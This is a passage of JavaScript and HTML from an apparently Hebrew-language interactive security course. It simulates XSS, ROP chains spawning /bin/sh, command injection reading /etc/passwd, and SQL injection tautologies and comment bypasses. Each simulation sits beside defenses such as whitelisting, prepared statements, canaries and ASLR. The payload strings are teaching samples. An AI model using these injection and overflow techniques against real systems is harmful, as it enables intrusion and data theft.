diag.innerHTML = `
<div class="p-3.5 rounded-xl bg-rose-50 border border-rose-200">
<strong class="text-rose-900 block mb-1">1. תגובה זדונית באתר תמים (Stored XSS)</strong>
התוקף משאיר באתר תגובה הכוללת טקסט רגיל וקוד <code>JavaScript</code>, והתגובה נכתבת באתר כמות שהיא ללא סינון.
</div>
<div class="p-3.5 rounded-xl bg-amber-50 border border-amber-200">
<strong class="text-amber-900 block mb-1">2. מדוע SOP אינה חוסמת?</strong>
כאשר הגולשים הבאים טוענים את הדף, הסקריפט הזדוני מגיע מתוך האתר התמים עצמו – ולכן מבחינת <code>same origin</code> הוא שייך לאותו אתר!
</div>
<div class="p-3.5 rounded-xl bg-rose-100 border-2 border-rose-400">
<strong class="text-rose-950 block mb-1">3. חשיפת ה-Cookie לתוקף 🍪</strong>
הגולשים מריצים את ה-JavaScript וחושפים לתוקף את ה-<code>cookie</code> שלהם ללא ידיעתם וללא ידיעת בעלי האתר!
</div>
`;
} else {
if (bR) bR.className = "mini-btn bg-emerald-600 text-white";
diag.innerHTML = `
<div class="p-3.5 rounded-xl bg-teal-50 border border-teal-200">
<strong class="text-teal-900 block mb-1">1. לחיצה על קישור ממולכד (Reflected XSS)</strong>
התוקף גורם למשתמש ללחוץ על הקישור:<br><code dir="ltr" class="text-[10px]">https://example.com/status?name=&lt;script&gt;...&lt;/script&gt;</code>
</div>
<div class="p-3.5 rounded-xl bg-amber-50 border border-amber-200">
<strong class="text-amber-900 block mb-1">2. שיקוף בקשת הלקוח בתגובת השרת</strong>
בתגובת השרת משוקפת בקשת הלקוח (מכאן השם <code>Reflected</code>), והסקריפט חוזר כחלק מדף ה-HTML של <code>example.com</code>.
</div>
<div class="p-3.5 rounded-xl bg-rose-100 border-2 border-rose-400">
<strong class="text-rose-950 block mb-1">3. הרצה על מחשב המשתמש 💥</strong>
הקוד הזדוני מורץ על מחשבו של המשתמש תחת ההרשאות של האתר התמים!
</div>
`;
}
}
/* ==========================================================================
INTERACTIVE PILL EXPLORERS (CHAPTER 7 STYLE) & MISSING MINI-SIM HANDLERS
========================================================================== */
const scWalkItems = [
{
icon: '📍',
name: '1. בעיית מציאת ה-Stack Pointer',
badge: 'אי-ודאות במיקום החוצץ',
desc: 'כדי שהמעבד יקפוץ אל ה-<code>shellcode</code> שבתוך ה-<code>buffer</code>, התוקף חייב לדעת מהי כתובת הזיכרון שבה יושב ה-<code>buffer</code> במחסנית — כלומר עליו למצוא את הערך המדויק (או המקורב) של ה-<strong>Stack Pointer</strong>. מכיוון שמיקום המחסנית עשוי להשתנות מעט בין הרצות, ידיעת הכתובת המדויקת אינה טריוויאלית.'
},
{
icon: '🛷',
name: '2. מדוע יש NOPs בתחילת הקוד?',
badge: 'מגלשת NOPs (NOP Sled)',
desc: 'כדי להתגבר על אי-הוודאות בערך ה-Stack Pointer, התוקף מרפד את תחילת ה-<code>buffer</code> בשורה ארוכה של פקודות סרק — <strong><code>NOPs</code> (No Operation)</strong>, שרק מקדמות את מונה הפקודות לפקודה הבאה. כך מספיק שכתובת החזרה הדרוסה תצביע ל<strong>ערך מקורב</strong> כלשהו בתוך אזור ה-<code>NOPs</code>, והמעבד יחליק לאורכם עד לתחילת ה-<code>shellcode</code>!'
},
{
icon: '🔄',
name: '3. מדוע מבצעים jmp find ואז call cont?',
badge: 'גילוי עצמי של כתובת המחרוזת',
desc: 'כדי להריץ פקודה (כמו <code>/bin/sh</code>), ה-<code>shellcode</code> זקוק לכתובת המחרוזת בזיכרון. הקפיצה <code>jmp find</code> מעבירה את הביצוע לסוף הקוד (ממש מעל המחרוזת), ושם הפקודה <code>call cont</code> <strong>דוחפת אוטומטית למחסנית את כתובת הבית הבא אחריה — שהיא בדיוק כתובת המחרוזת שלנו!</strong> בתווית <code>cont</code> שולפים (<code>pop</code>) כתובת זו ישר מהמחסנית לאוגר!'
},
{
icon: '🚫',
name: '4. מדוע xor eax, eax ולא mov eax, 0?',
badge: 'מניעת תו סיום מחרוזת (Null Byte)',
desc: 'הפקודה <code>mov eax, 0</code> מכילה בתים של אפס (<code>0x00</code>) בקוד המכונה שלה. מכיוון שפונקציות העתקת מחרוזת בשפת C מפרשות <code>0</code> כ<strong>תו סיום מחרוזת (Null Terminator)</strong>, ההעתקה לחוצץ תיעצר באמצע ה-<code>shellcode</code>! לעומתה, הפקודה <code>xor eax, eax</code> מאפסת את האוגר ללא אף בית של אפס בקוד המכונה.'
}
];
let scWalkIdx = 0;
let scWalkTimer = null;
function renderShellcodeExplorer() {
const pillsEl = document.getElementById('sc-walk-pills');
const cardEl = document.getElementById('sc-walk-card');
if (!pillsEl || !cardEl) return;
pillsEl.innerHTML = scWalkItems.map((it, i) => `
<button onclick="selectShellcodeItem(${i})" class="px-3 py-1.5 rounded-xl text-xs font-bold transition-all cursor-pointer border ${i === scWalkIdx ? 'bg-gradient-to-r from-emerald-600 to-teal-600 text-white border-emerald-700 shadow-xs scale-[1.02]' : 'bg-white text-slate-700 border-emerald-200 hover:bg-emerald-50'}">
${it.icon} ${it.name}
</button>
`).join('');
const cur = scWalkItems[scWalkIdx];
cardEl.innerHTML = `
<div class="space-y-2">
<div class="flex flex-wrap items-center justify-between gap-2 border-b border-emerald-100 pb-2">
<strong class="text-slate-900 font-black text-sm md:text-base">${cur.icon} ${cur.name}</strong>
<span class="px-2.5 py-0.5 rounded-full text-xs font-extrabold bg-emerald-100 text-emerald-900 border border-emerald-300">${cur.badge}</span>
</div>
<p class="text-xs md:text-sm text-slate-700 leading-relaxed">${cur.desc}</p>
</div>
`;
}
function selectShellcodeItem(i) { scWalkIdx = i; renderShellcodeExplorer(); }
function toggleShellcodeAutoWalk() {
const btn = document.getElementById('sc-walk-btn');
if (scWalkTimer) {
clearInterval(scWalkTimer); scWalkTimer = null;
if (btn) btn.textContent = '▶ סיור אוטומטי';
} else {
if (btn) btn.textContent = '⏸ עצור סיור';
scWalkTimer = setInterval(() => { scWalkIdx = (scWalkIdx + 1) % scWalkItems.length; renderShellcodeExplorer(); }, 2400);
}
}
const defWalkItems = [
{
icon: '🐤',
name: '1. שימוש בקנרית (Canary)',
desc: 'כתיבת ערך אקראי למחסנית מיד לפני כתובת החזרה, ובדיקה שערך זה לא השתנה לפני החזרה לתוכנית הקוראת.',
pro: 'יעילה מאוד בזיהוי גלישה רציפה במחסנית הדורסת את כתובת החזרה, ומונעת גם ניצול ROP במחסנית.',
con: 'דורשת הידור מחדש של הקוד ומוסיפה תקורה קלה; אינה מגנה על משתנים מקומיים שלפני הקנרית.'
},
{
icon: '🛑',
name: '2. חסימת הרצה במחסנית (DEP / NX)',
desc: 'חסימת האפשרות לביצוע קוד הנמצא במחסנית (כגון ה-<code>shell code</code>) על ידי סימון דפי המחסנית כנתונים בלבד.',
pro: 'נאכפת בחומרה/מערכת ההפעלה ללא צורך בהידור מחדש, ומנטרלת הרצת Shellcode במחסנית.',
con: 'אינה מונעת את דריסת כתובת החזרה עצמה, ולכן ניתנת לעקיפה באמצעות קפיצה לקוד קיים (Return to libc או ROP).'
},
{
icon: '🎲',
name: '3. רנדומיזציה של מיקום המחסנית',
desc: 'שינוי אקראי של מיקום המחסנית בזיכרון בכל הרצה של התוכנית.',
pro: 'מקשה מאוד על התוקף לדעת את הערך של ה-Stack Pointer כדי לקפוץ אל ה-Shellcode שבמחסנית.',
con: 'תוקף עשוי להגדיל את מגלשת ה-NOPs או לקפוץ לפונקציות מערכת שמיקומן אינו במחסנית.'
},
{
icon: '🔀',
name: '4. רנדומיזציה של פונקציות המערכת (ASLR)',
desc: 'הגרלת מיקומי ספריות ופונקציות המערכת בזיכרון בכל טעינה.',
pro: 'בולם מתקפות Return to System Call המנסות לקפוץ לפונקציות מערכת בכתובות קבועות וידועות.',
con: 'לעיתים נותרים בזיכרון רכיבים במיקום ידוע (כגון דרייברים ותוכנות צד שלישי) שניתן לנצלם ב-ROP.'
},
{
icon: '🧱',
name: '5. שימוש ב"דפי הגנה" (Guard Pages)',
desc: 'הצבת דפי זיכרון ללא הרשאות גישה בקצה אזורי זיכרון במערכת.',
pro: 'כל גלישה החוצה את גבול האזור פוגעת בדף ההגנה וגורמת מיד לחריגת חומרה ולעצירת התהליך.',
con: 'אינה מזהה גלישת חוצץ מקומית הדורסת את כתובת החזרה בתוך אותו דף זיכרון של המחסנית.'
}
];
let defWalkIdx = 0;
let defWalkTimer = null;
function renderDefensesExplorer() {
const pillsEl = document.getElementById('def-walk-pills');
const cardEl = document.getElementById('def-walk-card');
if (!pillsEl || !cardEl) return;
pillsEl.innerHTML = defWalkItems.map((it, i) => `
<button onclick="selectDefenseItem(${i})" class="px-3 py-1.5 rounded-xl text-xs font-bold transition-all cursor-pointer border ${i === defWalkIdx ? 'bg-gradient-to-r from-emerald-600 to-teal-600 text-white border-emerald-700 shadow-xs scale-[1.02]' : 'bg-white text-slate-700 border-emerald-200 hover:bg-emerald-50'}">
${it.icon} ${it.name}
</button>
`).join('');
const cur = defWalkItems[defWalkIdx];
cardEl.innerHTML = `
<div class="space-y-2.5 text-xs md:text-sm">
<strong class="text-slate-900 font-black text-base block">${cur.icon} ${cur.name}</strong>
<p class="text-slate-700 leading-relaxed">${cur.desc}</p>
<div class="grid grid-cols-1 md:grid-cols-2 gap-2.5 pt-1 text-xs">
<div class="p-3 bg-emerald-50 rounded-xl border border-emerald-200 text-emerald-950"><strong>✅ יתרונות:</strong> ${cur.pro}</div>
<div class="p-3 bg-rose-50 rounded-xl border border-rose-200 text-rose-950"><strong>⚠️ חסרונות:</strong> ${cur.con}</div>
</div>
</div>
`;
}
function selectDefenseItem(i) { defWalkIdx = i; renderDefensesExplorer(); }
function toggleDefensesAutoWalk() {
const btn = document.getElementById('def-walk-btn');
if (defWalkTimer) {
clearInterval(defWalkTimer); defWalkTimer = null;
if (btn) btn.textContent = '▶ סיור אוטומטי';
} else {
if (btn) btn.textContent = '⏸ עצור סיור';
defWalkTimer = setInterval(() => { defWalkIdx = (defWalkIdx + 1) % defWalkItems.length; renderDefensesExplorer(); }, 2400);
}
}
const pilWalkItems = [
{
icon: '📐',
name: '1. אלגוריתם ותאימות קוד מכונה (קומפיילר)',
badge: 'אימות שלמות המימוש',
desc: 'קודם לכל יש לוודא שהאלגוריתם אכן עושה מה שמצופה ממנו, ושהתוכנית אכן מממשת את האלגוריתם כהלכה. במקרים שבהם נדרשת רמת בטיחות גבוהה במיוחד, <strong>יש לבדוק שקוד המכונה אכן תואם לקוד המקור — ולא נגרמו לו שינויים כתוצאה מהשימוש בקומפיילר!</strong>'
},
{
icon: '⏱️',
name: '2. טיפול ב-race conditions ומניעת deadlocks',
badge: 'הגנה מפני מניעת שירות (DoS)',
desc: 'חובה לטפל במצבי מרוץ (<code>race conditions</code>) ולמנוע קיפאון (<code>deadlocks</code>) בתוכנית. תוקף יכול לנצל מצבים כאלו שלא טופלו כהלכה על מנת לבצע <strong>התקפת מניעת שירות (Denial of Service)</strong>.'
},
{
icon: '📂',
name: '3. אינטראקציה עם הסביבה (grep ו-PATH)',
badge: 'מניעת הרצת תוכנית שתולה',
desc: 'כאשר כותב התוכנית מרשה למשתמש להשתמש בתוכנית מערכת חיצונית כגון <strong><code>grep</code></strong>, חובה לוודא שהתוכנית המופעלת היא אכן זו הנמצאת <strong>במיקום ספציפי</strong>, ולא תוכנית אחרת בעלת אותו שם שנשתלה במיקום אחר ומופעלת מכיוון שהתוקף הצליח לשנות את ה-<strong><code>PATH</code></strong> כך שיכיל את הספרייה הרצויה עבורו בהתחלה!'
},
{
icon: '🖥️',
name: '4. סינון וקנוניקליזציה של הפלט (Output)',
badge: 'הגנה על משתמשי התוכנית',
desc: 'מחד, הפלט כבר לא יכול להזיק לתוכנית עצמה; אך מאידך <strong>הפלט יכול להזיק למשתמשים בתוכנית!</strong> דוגמה אחת היא <strong>XSS</strong>, ודוגמה שנייה היא <strong>פלט טקסט אשר מתפרש בטרמינל שעליו הוא מוצג כפקודות</strong> (המשתמש סופג נזק מפקודות זדוניות שהורצו במחשבו לאחר סיום התוכנית). לכן יש לבצע סינון וקנוניקליזציה גם עבור הפלט.'
},
{
icon: '🔓',
name: '5. קוד פתוח לעומת קוד סגור',
badge: 'שקיפות מול הסתרה',
desc: 'בקוד סגור לתוקף יש גישה רק לקובץ הבינארי (מה שמחייב הנדסה לאחור), אך פחות עיניים חיצוניות מבקרות את הקוד. בקוד פתוח הקוד גלוי גם לתוקפים וגם לקהילה רחבה שמאתרת ומתקנת חולשות במהירות. בשתי הגישות — הביטחון נשען על כתיבת קוד בטוח, קנוניקליזציה ובדיקות חדירה.'
}
];
let pilWalkIdx = 0;
let pilWalkTimer = null;
function renderPillarsExplorer() {
const pillsEl = document.getElementById('pil-walk-pills');
const cardEl = document.getElementById('pil-walk-card');
if (!pillsEl || !cardEl) return;
pillsEl.innerHTML = pilWalkItems.map((it, i) => `
<button onclick="selectPillarItem(${i})" class="px-3 py-1.5 rounded-xl text-xs font-bold transition-all cursor-pointer border ${i === pilWalkIdx ? 'bg-gradient-to-r from-emerald-600 to-teal-600 text-white border-emerald-700 shadow-xs scale-[1.02]' : 'bg-white text-slate-700 border-emerald-200 hover:bg-emerald-50'}">
${it.icon} ${it.name}
</button>
`).join('');
const cur = pilWalkItems[pilWalkIdx];
cardEl.innerHTML = `
<div class="space-y-2">
<div class="flex flex-wrap items-center justify-between gap-2 border-b border-emerald-100 pb-2">
<strong class="text-slate-900 font-black text-sm md:text-base">${cur.icon} ${cur.name}</strong>
<span class="px-2.5 py-0.5 rounded-full text-xs font-extrabold bg-emerald-100 text-emerald-900 border border-emerald-300">${cur.badge}</span>
</div>
<p class="text-xs md:text-sm text-slate-700 leading-relaxed">${cur.desc}</p>
</div>
`;
}
function selectPillarItem(i) { pilWalkIdx = i; renderPillarsExplorer(); }
function togglePillarsAutoWalk() {
const btn = document.getElementById('pil-walk-btn');
if (pilWalkTimer) {
clearInterval(pilWalkTimer); pilWalkTimer = null;
if (btn) btn.textContent = '▶ סיור אוטומטי';
} else {
if (btn) btn.textContent = '⏸ עצור סיור';
pilWalkTimer = setInterval(() => { pilWalkIdx = (pilWalkIdx + 1) % pilWalkItems.length; renderPillarsExplorer(); }, 2400);
}
}
/* ==========================================================================
CONTROLLERS FOR THE 7 DEEP INTERACTIVE SIMULATIONS
========================================================================== */
// 1. DEEP MITM & DNS SPOOFING CONTROLLER
const drop_catalog = {
'g_pop_rdi': { id: 'g_pop_rdi', addr: '0x400683', code: 'pop rdi; ret', desc: 'שולף ערך מהמחסנית לאוגר RDI' },
'g_binsh':   { id: 'g_binsh',   addr: '0x601000', code: '"/bin/sh" (Data)', desc: 'כתובת המחרוזת בזיכרון' },
'g_system':  { id: 'g_system',  addr: '0x400550', code: 'system()', desc: 'קריאה לפונקציה system(RDI)' }
};
let drop_stack = ['g_pop_rdi', 'g_binsh', 'g_system'];
let drop_stepIdx = 0;
function drop_render() {
const slotsEl = document.getElementById('drop-stack-slots');
if (!slotsEl) return;
if (drop_stack.length === 0) {
slotsEl.innerHTML = '<div class="p-3 rounded-xl bg-slate-50 border border-dashed border-slate-300 text-center text-slate-400">המחסנית ריקה — לחצו על פריטים משמאל להוספה</div>';
} else {
slotsEl.innerHTML = drop_stack.map((id, i) => {
const it = drop_catalog[id];
const isCur = (i === drop_stepIdx);
return `<div class="p-2.5 rounded-xl border-2 flex items-center justify-between ${isCur ? 'bg-emerald-50 border-emerald-500 font-bold' : 'bg-slate-50 border-slate-200'}">
<span>Stack[${i}]: ${it.code}</span>
<span class="text-teal-700 text-[11px]">${it.addr}</span>
</div>`;
}).join('');
}
}
function drop_addItem(id) {
if (drop_stack.length < 4) {
drop_stack.push(id);
drop_stepIdx = 0;
drop_render();
}
}
function drop_clear() {
drop_stack = [];
drop_stepIdx = 0;
drop_render();
const c = document.getElementById('drop-console');
if (c) c.textContent = '> Stack cleared. Build a new 64-bit ROP chain.';
}
function drop_loadPreset(type) {
drop_stepIdx = 0;
const rip = document.getElementById('drop-reg-rip');
const rdi = document.getElementById('drop-reg-rdi');
const con = document.getElementById('drop-console');
if (type === 'correct') {
drop_stack = ['g_pop_rdi', 'g_binsh', 'g_system'];
if (rip) rip.textContent = '0x400683';
if (rdi) rdi.textContent = '0x000000';
if (con) con.innerHTML = '&gt; Loaded valid 64-bit ROP chain:\n  [0] pop rdi; ret (0x400683)\n  [1] "/bin/sh"    (0x601000)\n  [2] system()     (0x400550)';
} else if (type === 'nx_fault') {
drop_stack = ['g_binsh', 'g_system'];
if (rip) rip.textContent = '0x601000';
if (rdi) rdi.textContent = '0x000000';
if (con) con.innerHTML = '&gt; [!] Direct jump to 0x601000 ("/bin/sh")...\n&gt; [X] SIGSEGV: NX-Bit / DEP Violation!\n&gt; Data segment is non-executable!';
} else {
drop_stack = ['g_system'];
if (rip) rip.textContent = '0x400550';
if (rdi) rdi.textContent = '0x000000';
if (con) con.innerHTML = '&gt; [!] Jumping directly to system()...\n&gt; [X] Fault: RDI is 0x000000 (NULL)! You must load "/bin/sh" into RDI first using pop rdi; ret!';
}
drop_render();
}
function drop_executeChain() {
const rip = document.getElementById('drop-reg-rip');
const rdi = document.getElementById('drop-reg-rdi');
const con = document.getElementById('drop-console');
if (!con || drop_stack.length === 0) return;
if (drop_stack[0] === 'g_pop_rdi' && drop_stack[1] === 'g_binsh' && drop_stack[2] === 'g_system') {
if (drop_stepIdx === 0) {
rip.textContent = '0x400683 (pop rdi)';
rdi.textContent = '0x601000 ("/bin/sh")';
con.innerHTML = '&gt; Step 1: ret jumped to 0x400683 (pop rdi; ret)\n&gt; Popped Stack[1] (0x601000) into register RDI!\n&gt; Next ret will jump to Stack[2] (system)...';
drop_stepIdx = 2;
} else {
rip.textContent = '0x400550 (system)';
rdi.textContent = '0x601000 ("/bin/sh")';
con.innerHTML = '&gt; Step 2: ret jumped to system() at 0x400550\n&gt; Executing system(RDI = "/bin/sh")...\n&gt; # ROOT SHELL SPAWNED SUCCESSFULLY (Bypassed DEP/NX)!';
drop_stepIdx = 0;
}
drop_render();
} else {
drop_loadPreset(drop_stack[0] === 'g_binsh' ? 'nx_fault' : 'bad_arg');
}
}
// 4. DEEP COMMAND INJECTION CONTROLLER
function dcmd_set(val) {
const inp = document.getElementById('dcmd-input');
if (inp) { inp.value = val; dcmd_execute(); }
}
function dcmd_updatePreview() {
const inp = document.getElementById('dcmd-input');
const line = document.getElementById('dcmd-code-line');
if (inp && line) {
line.textContent = `let command = "ping -c 2 " + "${inp.value}";`;
}
}
function dcmd_execute() {
dcmd_updatePreview();
const raw = (document.getElementById('dcmd-input')?.value || '').trim();
const isSafe = document.getElementById('dcmd-safe-toggle')?.checked;
const term = document.getElementById('dcmd-terminal');
const exp = document.getElementById('dcmd-explain');
if (!term || !exp) return;
if (isSafe) {
const validIp = /^[0-9.]+$/.test(raw);
if (!validIp) {
term.textContent = `root@webserver:/var/www$ [BLOCKED BY ValidateInput]\nError: Input "${raw}" contains illegal characters outside whitelist [0-9.]!`;
exp.innerHTML = '🛡️ <strong>נבלם על ידי פונקציית השירות (Whitelist):</strong> הקלט הכיל רווחים או תווי הפרדה של ה-Shell ולכן נדחה על הסף לפני שהועבר לפקודת המערכת!';
return;
}
}
if (raw === '8.8.8.8') {
term.textContent = `root@webserver:/var/www$ ping -c 2 8.8.8.8\nPING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.\n64 bytes from 8.8.8.8: icmp_seq=1 ttl=118 time=1.12 ms\n--- 8.8.8.8 ping statistics ---\n2 packets transmitted, 2 received, 0% packet loss`;
exp.innerHTML = '✅ <strong>הרצה תקינה:</strong> הוזנה כתובת IP חוקית ללא מפרידי פקודות, והשרת הריץ את פקודת ה-<code>ping</code> בלבד.';
} else if (raw.includes('ls')) {
term.textContent = `root@webserver:/var/www$ ${'ping -c 2 ' + raw}\n64 bytes from 8.8.8.8: time=1.05 ms\n--- Injected Command Output (ls -la) ---\n-rw-r--r-- 1 www-data www-data  421 index.php\n-rw-r----- 1 root     www-data 1290 config_secrets.inc`;
exp.innerHTML = '🚨 <strong>החדרת פקודות עם נקודה-פסיק (<code>;</code>):</strong> המעטפת סיימה את פקודת ה-<code>ping</code> ומיד הריצה את הפקודה השנייה <code>ls -la</code> שחשפה את קובצי השרת!';
} else if (raw.includes('/etc/passwd')) {
term.textContent = `root@webserver:/var/www$ ${'ping -c 2 ' + raw}\n--- CRITICAL DATA LEAK (/etc/passwd) ---\nroot:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nalice:x:1000:1000:Alice:/home/alice:/bin/bash`;
exp.innerHTML = '💥 <strong>החדרת פקודות עם אופרטור <code>&amp;&amp;</code>:</strong> לאחר הצלחת הפקודה הראשונה, המעטפת הריצה את <code>cat /etc/passwd</code> והדליפה את קובץ המשתמשים של המערכת!';
} else {
term.textContent = `root@webserver:/var/www$ ${'ping -c 2 ' + raw}\n--- Injected Pipe Execution ---\nwww-data (uid=33) — Executed via Pipe '|' bypassing bad_chars!`;
exp.innerHTML = '⚠️ <strong>עקיפת רשימה שחורה באמצעות צינור (Pipe <code>|</code>):</strong> תו הצינור מנתב את הפלט לפקודה חדשה ואינו מופיע ברשימת <code>bad_chars</code> השחורה!';
}
}
// 5. DEEP SQL INJECTION PARSER & DB ENGINE CONTROLLER
const dsqli_rows = [
{ id: 1, name: 'admin', role: 'System Administrator', secret: '$45,000 / ROOT_KEY_99' },
{ id: 2, name: 'BOB',   role: 'Standard User',        secret: '$11,200 / bob_profile' },
{ id: 3, name: 'alice', role: 'Security Analyst',     secret: '$18,500 / alice_audit' }
];
function dsqli_load(u, p) {
const uEl = document.getElementById('dsqli-user');
const pEl = document.getElementById('dsqli-pass');
if (uEl) uEl.value = u;
if (pEl) pEl.value = p;
dsqli_update();
}
function dsqli_update() {
const u = document.getElementById('dsqli-user')?.value || '';
const p = document.getElementById('dsqli-pass')?.value || '';
const isPrep = document.getElementById('dsqli-prep-toggle')?.checked;
const qBox = document.getElementById('dsqli-query-box');
const errBox = document.getElementById('dsqli-syntax-err');
const tbody = document.getElementById('dsqli-tbody');
const fb = document.getElementById('dsqli-feedback');
if (!qBox || !tbody || !fb) return;
if (isPrep) {
errBox.classList.add('hidden');
qBox.innerHTML = `<span class="text-emerald-400 font-bold">PREPARED STATEMENT:</span> SELECT * FROM Table1 WHERE name = <span class="bg-emerald-900 px-1.5 py-0.5 rounded text-white">?</span> AND pass = <span class="bg-emerald-900 px-1.5 py-0.5 rounded text-white">?</span><br><span class="text-slate-400">// Bound Param 1 (Literal String): "${u.replace(/</g,'&lt;')}"</span>`;
const matched = dsqli_rows.filter(r => r.name === u);
tbody.innerHTML = dsqli_rows.map(r => {
const m = matched.some(x => x.id === r.id);
return `<tr class="${m ? 'bg-emerald-100 font-bold text-emerald-950' : 'text-slate-400 opacity-60'}"><td class="p-2 border-b">${r.id}</td><td class="p-2 border-b">${r.name}</td><td class="p-2 border-b">${r.role}</td><td class="p-2 border-b">${m ? r.secret : '********'}</td></tr>`;
}).join('');
fb.innerHTML = '🛡️ <strong>מוגן באמצעות Prepared Statement:</strong> מבנה השאילתה קומפל מראש! המחרוזת שהוזנה מחופשת כנתון טקסטואלי רגיל בלבד ואינה יכולה לשנות את הלוגיקה של תנאי ה-<code>WHERE</code>.';
return;
}
const beforeComment = u.split('--')[0];
const quoteCount = (beforeComment.match(/'/g) || []).length;
const hasSyntaxErr = (!u.includes('--') && quoteCount % 2 !== 0);
if (hasSyntaxErr) errBox.classList.remove('hidden'); else errBox.classList.add('hidden');
if (u.includes('--')) {
const parts = u.split('--');
qBox.innerHTML = `SELECT * FROM Table1 WHERE name = '<span class="bg-rose-900/80 text-rose-200 px-1 rounded">${parts[0]}</span>' <span class="text-slate-500 line-through italic">-- ${parts[1] || ''}' AND pass = '${p}'</span>`;
} else {
qBox.innerHTML = `SELECT * FROM Table1 WHERE name = '<span class="bg-rose-900/80 text-rose-200 px-1 rounded">${u}</span>' AND pass = '${p}';`;
}
let matched = [];
const ul = u.toLowerCase();
if (!hasSyntaxErr && (ul.includes("or '1'='1") || ul.includes("or 2>1") || ul.includes("or 'a'='a") || ul.includes("'test'='te'+'st") || ul.includes("or 6=6"))) {
matched = dsqli_rows;
fb.innerHTML = '🚨 <strong>פריצת SQL Injection מלאה (טאוטולוגיה / שקילות לוגית)!</strong> תנאי ה-<code>WHERE</code> הפך ל-<code>TRUE</code> עבור כל השורות בטבלה, וכל הרשומות והמשכורות נחשפו לתוקף!';
} else if (u.trim().startsWith("admin'") && u.includes('--')) {
matched = [dsqli_rows[0]];
fb.innerHTML = '🚨 <strong>עקיפת אימות באמצעות הערת SQL (<code>admin\' --</code>):</strong> סימן ההערה <code>--</code> גרם למנוע ה-SQL להתעלם מבדיקת הסיסמה שאחריו והכניס את התוקף ישירות כ-<code>admin</code>!';
} else {
matched = dsqli_rows.filter(r => r.name === u);
fb.innerHTML = matched.length ? `✅ נשלפה הרשומה החוקית של <code>${u}</code> בלבד.` : 'ℹ️ לא נמצאו רשומות התואמות את השם שהוזן.';
}
tbody.innerHTML = dsqli_rows.map(r => {
const m = matched.some(x => x.id === r.id);
return `<tr class="${m ? 'bg-amber-100 font-bold text-slate-900' : 'text-slate-400 opacity-60'}"><td class="p-2 border-b">${r.id}</td><td class="p-2 border-b">${r.name}</td><td class="p-2 border-b">${r.role}</td><td class="p-2 border-b">${m ? r.secret : '********'}</td></tr>`;
}).join('');
}
// 6. DEEP XSS DOM & UNICODE CONTROLLER
let dxss_comments = [
{ author: 'Alice (גולשת תמימה)', raw: 'איזה אתר מועיל! כיף לקרוא כאן.' }
];
function dxss_post(payload) {
const inp = document.getElementById('dxss-input');
if (inp && payload) inp.value = payload;
const text = inp ? inp.value : payload;
dxss_comments = [
{ author: 'Alice (גולשת תמימה)', raw: 'איזה אתר מועיל! כיף לקרוא כאן.' },
{ author: 'Attacker (תגובה חדשה באתר)', raw: text }
];
dxss_render();
}
function dxss_render() {
const feed = document.getElementById('dxss-feed');
const isSan = document.getElementById('dxss-sanitize')?.checked;
const alertBox = document.getElementById('dxss-alert-box');
const alertMsg = document.getElementById('dxss-alert-msg');
const exp = document.getElementById('dxss-explain');
if (!feed || !exp) return;
alertBox.classList.add('hidden');
feed.innerHTML = dxss_comments.map(c => {
let canonical = c.raw.replace(/\\u003c/gi, '<').replace(/\\u003e/gi, '>');
if (isSan) {
const safe = canonical.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
return `<div class="p-3 rounded-2xl bg-emerald-50/70 border border-emerald-200"><strong class="text-emerald-950 block mb-0.5">${c.author}:</strong><div class="font-mono text-slate-700" dir="ltr">${safe}</div></div>`;
} else {
const hasScript = /<script|<img|stealCookie/i.test(canonical);
if (hasScript && alertBox && alertMsg) {
alertBox.classList.remove('hidden');
alertMsg.textContent = `Executed in https://forum.example.com origin! Stolen document.cookie = "SID=9981_AUTH"`;
}
return `<div class="p-3 rounded-2xl ${hasScript ? 'bg-rose-50 border-2 border-rose-300' : 'bg-slate-50 border border-slate-200'}"><strong class="text-slate-900 block mb-0.5">${c.author}:</strong>
<!-- Heap & Global Data Overflows Card (Section 10.3 Fidelity) -->
<div class="my-6 p-6 rounded-3xl bg-gradient-to-br from-indigo-50/60 via-white to-emerald-50/40 border-2 border-indigo-200/90 shadow-sm text-slate-800">
<div class="flex flex-col sm:flex-row sm:items-center justify-between border-b border-indigo-200/80 pb-3 mb-4 gap-2">
<div>
<div class="text-xs font-bold text-indigo-800 uppercase tracking-wider mb-0.5">הרחבה לימודית מרכזית • גלישות זיכרון מעבר למחסנית</div>
<h4 class="text-lg md:text-xl font-black text-slate-900">סוגים נוספים של התקפות גלישת זיכרון: Heap Overflow ו-Global Data Area Overflow</h4>
</div>
<span class="bg-indigo-100 text-indigo-900 text-xs px-3 py-1 rounded-full border border-indigo-300 font-bold self-start sm:self-auto shrink-0">Heap &amp; Global Overflows</span>
</div>
<p class="text-xs md:text-sm text-slate-700 leading-relaxed mb-4">
פרט ל-<code>Stack-based Buffer Overflow</code>, קיימים סוגים נוספים של התקפות גלישת זיכרון באזורים שבהם אין כתובת חזרה ישירה של פונקציה. כיצד מצליח התוקף להשתלט על זרימת הביצוע באזורים אלו?
</p>
<div class="grid grid-cols-1 md:grid-cols-2 gap-4 text-xs md:text-sm">
<div class="bg-white p-4 rounded-2xl border border-indigo-200 shadow-xs space-y-2">
<strong class="text-indigo-950 text-base block">1. גלישת ערימה (Heap Overflow) ודריסת מצביע פונקציה</strong>
<p class="text-slate-700 leading-relaxed">
באזור ההקצאה הדינמית (<code>Heap</code>, המוקצה באמצעות <code>malloc</code>), תוכניות רבות שומרות רשימת רשומות/מבנים לעיבוד קלט (כגון <code>typedef struct chunk { char inp[64]; void (*process)(char *); } chunk_t;</code>). המבנה מכיל חוצץ קלט (<code>inp</code>) ומיד אחריו <strong>מצביע לפונקציה</strong> (<code>process</code>, למשל מצביע לפונקציה <code>showlen</code>). אם הקלט נקרא ל-<code>next-&gt;inp</code> באמצעות פונקציה לא בטוחה כמו <code>gets</code>, התוקף מזריק 64 בתים של מגלשת <code>NOPs</code> ו-<code>Shellcode</code> ומיד אחריהם דורס את המצביע <code>next-&gt;process</code> כך שיצביע לתחילת ה-<code>inp</code>! ברגע שהתוכנית קוראת ל-<code>next-&gt;process(next-&gt;inp)</code> – היא מריצה את ה-Shellcode!
</p>
</div>
<div class="bg-white p-4 rounded-2xl border border-emerald-200 shadow-xs space-y-2">
<strong class="text-emerald-950 text-base block">2. גלישה באזור הנתונים הגלובליים (Global Data Area Overflow)</strong>
<p class="text-slate-700 leading-relaxed">
